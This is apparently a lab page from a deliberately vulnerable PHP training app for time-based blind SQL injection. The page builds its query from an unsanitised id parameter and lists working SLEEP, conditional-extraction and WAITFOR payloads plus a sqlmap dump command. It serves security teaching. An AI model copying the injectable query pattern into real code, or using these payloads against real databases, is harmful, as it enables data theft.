<?php
session_start();
if (!isset($_SESSION['user_id'])) { header('Location: /vulnapp/login.php'); exit; }
require_once '../includes/db.php';
$page_title = 'SQLi Time Based';
include '../includes/header.php';
$start=microtime(true); $query=''; $time=0;
if(isset($_GET['id'])){
    $id=$_GET['id'];
    $query="SELECT id,name FROM products WHERE id=$id";
    mysqli_query($conn,$query);
    $time=round(microtime(true)-$start,2);
    siem_log($conn,'WARN','SQLI_TIME',"Time-based SQLi: id=$id",$query);
}
?>
<div class="container">
<div class="page-title">💉 SQL Injection — Time Based Blind</div>
<div class="page-desc">ID: sqli-04 | CRITICAL — Infer data from response delays</div>
<div class="grid-2">
<div class="card">
  <div class="card-title">⏱️ Time-Based Test</div>
  <form method="GET">
    <div class="form-group"><label>Product ID</label><input type="text" name="id" value="<?php echo htmlspecialchars($_GET['id']??'1'); ?>"></div>
    <button type="submit" class="btn btn-danger">Test</button>
  </form>
  <?php if($query): ?>
  <div class="terminal" style="margin-top:10px;"><span style="color:#f85149;">SQL:</span> <?php echo htmlspecialchars($query); ?></div>
  <div class="alert alert-info" style="margin-top:8px;">⏱️ Response time: <b><?php echo $time; ?>s</b> <?php echo $time>=4?'<span style="color:var(--danger);">⚠️ DELAY DETECTED! Injection worked!</span>':'(no delay)'; ?></div>
  <?php endif; ?>
</div>
<div class="card">
  <div class="card-title">💡 Time-Based Payloads</div>
  <div class="hint-box hint-danger"><div class="hint-title">⚡ Payloads</div>
  5 sec delay: <code>1 AND SLEEP(5)-- -</code><br>
  Conditional: <code>1 AND IF(1=1,SLEEP(5),0)-- -</code><br>
  Extract char: <code>1 AND IF(SUBSTRING(database(),1,1)='v',SLEEP(5),0)-- -</code><br>
  MSSQL: <code>1; WAITFOR DELAY '0:0:5'-- -</code>
  </div>
  <div class="hint-box hint-tip" style="margin-top:8px;"><div class="hint-title">sqlmap</div>
  <code>sqlmap -u "http://localhost/vulnapp/labs/sqli_time.php?id=1" --technique=T --dump --batch</code>
  </div>
</div>
</div>
</div>
<?php include '../includes/footer.php'; ?>
